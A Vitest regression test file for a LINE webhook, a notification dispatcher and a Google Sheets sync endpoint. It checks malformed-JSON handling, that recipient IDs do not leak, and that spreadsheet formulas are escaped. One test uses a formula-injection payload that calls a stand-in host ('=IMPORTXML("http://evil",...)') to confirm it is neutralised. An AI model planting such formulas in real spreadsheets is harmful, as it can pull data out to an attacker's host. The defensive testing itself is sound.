import { describe, it, expect, vi, afterEach } from 'vitest'
import { createHmac } from 'node:crypto'
import { onRequestPost as lineWebhookPost } from './line-webhook.js'
import { onRequestPost as sheetsSyncPost } from './sheets-sync.js'
import { dispatchServerRepairNotification } from './line-dispatch.js'
import { createAuthToken } from './_auth.js'

const ENV = { AUTH_SECRET: 'round6-webhook-secret' }
const SECRET = 'line-secret'

function sign(raw) {
  return createHmac('sha256', SECRET).update(raw).digest('base64')
}

afterEach(() => {
  vi.unstubAllGlobals()
  vi.restoreAllMocks()
})

describe('round 6 webhook/notify/sheets regressions', () => {
  it('B-10: malformed line_contacts JSON is not overwritten by a webhook contact update', async () => {
    const updates = []
    const db = {
      prepare: (sql) => {
        const rec = { sql, args: [] }
        const bound = {
          bind: (...args) => { rec.args = args; return bound },
          first: async () => {
            if (sql.includes('SELECT value FROM appconfigs') && rec.args[0] === 'line_settings') {
              return { value: JSON.stringify({ channel_access_token: 'tok' }) }
            }
            if (sql.includes('SELECT value, updated_at FROM appconfigs') && rec.args[0] === 'line_contacts') {
              return { value: '{broken-json', updated_at: '2026-12-15T00:00:00.000Z' }
            }
            if (sql.includes('SELECT value FROM appconfigs') && rec.args[0] === 'line_contacts') {
              return { value: '{broken-json' }
            }
            return null
          },
          run: async () => {
            updates.push({ sql, args: rec.args })
            return {}
          },
          all: async () => ({ results: [] }),
        }
        return bound
      },
    }
    vi.stubGlobal('fetch', vi.fn(async () => ({ ok: true, json: async () => ({}) })))
    const raw = JSON.stringify({
      events: [{
        type: 'message',
        replyToken: 'R1',
        source: { type: 'group', groupId: 'CGROUP1' },
        message: { type: 'text', text: 'hello' },
      }],
    })
    const res = await lineWebhookPost({
      request: {
        text: () => Promise.resolve(raw),
        url: 'https://x.test/api/line-webhook',
        headers: { get: (k) => (String(k).toLowerCase() === 'x-line-signature' ? sign(raw) : null) },
      },
      env: { ...ENV, DB: db, LINE_CHANNEL_SECRET: SECRET },
    })
    expect(res.status).toBe(500)
    expect(updates.some((u) => u.sql.includes('UPDATE appconfigs SET value') && u.args.includes('line_contacts'))).toBe(false)
  })

  it('A-09: dispatch error payload does not expose recipient LINE IDs', async () => {
    vi.stubGlobal('fetch', vi.fn(async () => ({ ok: false, status: 400, text: async () => 'bad request' })))
    const db = {
      prepare: () => {
        const stmt = {
          bind: () => stmt,
          run: async () => ({ meta: { changes: 1 } }),
          first: async () => ({
            value: JSON.stringify({
              is_enabled: true,
              channel_access_token: 'token',
              supervisors: [{ name: 'Boss', user_id: 'U11111111111111111111111111111111' }],
            }),
          }),
          all: async () => ({ results: [] }),
        }
        return stmt
      },
    }
    const result = await dispatchServerRepairNotification(db, {}, 'new_repair', {
      id: 'rr-1',
      repair_type: 'COMPLEX',
      status: 'PENDING',
      machine_mc: 'MC-1',
    })
    expect(result.ok).toBe(false)
    expect(JSON.stringify(result)).not.toContain('U11111111111111111111111111111111')
  })

  it('A-10/A-19: sheets header labels are escaped against formulas and malformed body returns 400', async () => {
    const token = await createAuthToken(ENV, { uid: 'admin-1', role: 'admin' })
    const fetchMock = vi.fn(async () => new Response(JSON.stringify({ ok: true }), { status: 200 }))
    vi.stubGlobal('fetch', fetchMock)

    const res = await sheetsSyncPost({
      request: {
        json: async () => ({
          sheetName: 'Test',
          columns: [{ key: 'a', label: '=IMPORTXML("http://evil","//a")' }],
          rows: [{ a: '=1+1' }],
        }),
        url: 'https://x.test/api/sheets-sync',
        headers: { get: (k) => (String(k).toLowerCase() === 'authorization' ? `Bearer ${token}` : null) },
      },
      env: { ...ENV, VITE_SHEETS_SYNC_WEBHOOK: 'https://script.google.test/exec' },
    })
    expect(res.status).toBe(200)
    expect(fetchMock).toHaveBeenCalledTimes(1)
    const outBody = JSON.parse(fetchMock.mock.calls[0][1].body)
    expect(outBody.values[0][0]).toBe("'=IMPORTXML(\"http://evil\",\"//a\")")
    expect(outBody.values[1][0]).toBe("'=1+1")

    const bad = await sheetsSyncPost({
      request: {
        json: async () => ({ sheetName: 'Test', columns: [], rows: [] }),
        url: 'https://x.test/api/sheets-sync',
        headers: { get: (k) => (String(k).toLowerCase() === 'authorization' ? `Bearer ${token}` : null) },
      },
      env: { ...ENV, VITE_SHEETS_SYNC_WEBHOOK: 'https://script.google.test/exec' },
    })
    expect(bad.status).toBe(400)

    const nullBody = await sheetsSyncPost({
      request: {
        json: async () => null,
        url: 'https://x.test/api/sheets-sync',
        headers: { get: (k) => (String(k).toLowerCase() === 'authorization' ? `Bearer ${token}` : null) },
      },
      env: { ...ENV, VITE_SHEETS_SYNC_WEBHOOK: 'https://script.google.test/exec' },
    })
    expect(nullBody.status).toBe(400)
  })
})
